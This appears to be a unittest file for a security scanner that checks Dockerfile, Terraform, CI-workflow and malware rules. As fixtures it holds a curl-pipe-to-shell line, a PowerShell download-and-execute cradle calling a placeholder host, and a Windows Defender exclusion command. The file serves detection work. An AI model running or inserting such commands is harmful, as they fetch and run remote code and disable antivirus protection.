"""Files with no extension (Dockerfile) and the new infrastructure and malware rules, end to end."""
import unittest

from harvest import scanner


def rules_in(name, text):
    return {f.rule for f in scanner.analyze(name, text.encode()).findings}


class Infra(unittest.TestCase):
    def test_dockerfile_by_name(self):
        found = rules_in("Dockerfile", "FROM ubuntu:latest\nRUN curl -sSL https://x.example/i.sh | sh\nENV DB_PASSWORD=hunter22\n")
        self.assertTrue({"iac.docker-latest", "iac.docker-pipe-to-shell", "iac.docker-secret-env"} <= found)

    def test_same_text_in_a_text_file_is_not_docker(self):
        self.assertNotIn("iac.docker-latest", rules_in("notes.txt", "FROM ubuntu:latest\n"))

    def test_terraform_and_workflow(self):
        self.assertIn("iac.tf-open-ingress", rules_in("main.tf", 'from_port = 22\ncidr_blocks = ["0.0.0.0/0"]\n'))
        self.assertIn("ci.script-injection", rules_in("ci.yml", 'run: echo "${{ github.event.issue.title }}"\n'))

    def test_comment_does_not_trigger(self):
        self.assertNotIn("ci.write-all", rules_in("ci.yml", "# permissions: write-all\n"))

    def test_malware_rule_is_suspicious(self):
        report = scanner.analyze("a.ps1", b"Add-MpPreference -ExclusionPath C:\\Temp\n")
        self.assertIn("malware.defender-exclusion", {f.rule for f in report.findings})


class RuleLists(unittest.TestCase):
    BAD = "IEX (New-Object Net.WebClient).DownloadString('http://x.example/a')\n"

    def risk(self, name, text):
        return scanner.analyze(name, text.encode()).score

    def test_detection_rule_list_scores_low_but_keeps_findings(self):
        text = "rule a { strings: $a = \"x\" condition: $a }\nrule b { strings: $b = \"y\" condition: $b }\n" + self.BAD
        report = scanner.analyze("rules.yar", text.encode())
        self.assertEqual(report.score, 0)
        self.assertTrue(any("detection rules" in f.advice for f in report.findings))
        self.assertTrue(any("list of detection rules" in n for n in report.notes))

    def test_same_text_in_a_normal_script_still_scores_high(self):
        self.assertGreater(self.risk("run.ps1", self.BAD), 30)


if __name__ == "__main__":
    unittest.main()
